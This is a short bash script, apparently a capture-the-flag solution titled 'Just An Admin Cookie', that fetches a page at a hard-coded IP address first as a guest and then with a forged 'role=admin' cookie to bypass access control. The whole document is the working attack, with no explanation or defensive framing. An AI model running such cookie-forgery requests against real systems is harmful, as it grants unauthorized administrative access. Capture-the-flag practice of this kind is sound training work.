#!/usr/bin/env bash
# Just An Admin Cookie — تزوير كوكي الدور
set -euo pipefail
BASE="http://63.177.115.86/w3/"
echo "[*] default (guest):"; curl -s "$BASE"; echo
echo "[*] forged cookie role=admin:"; curl -s -b 'role=admin' "$BASE"
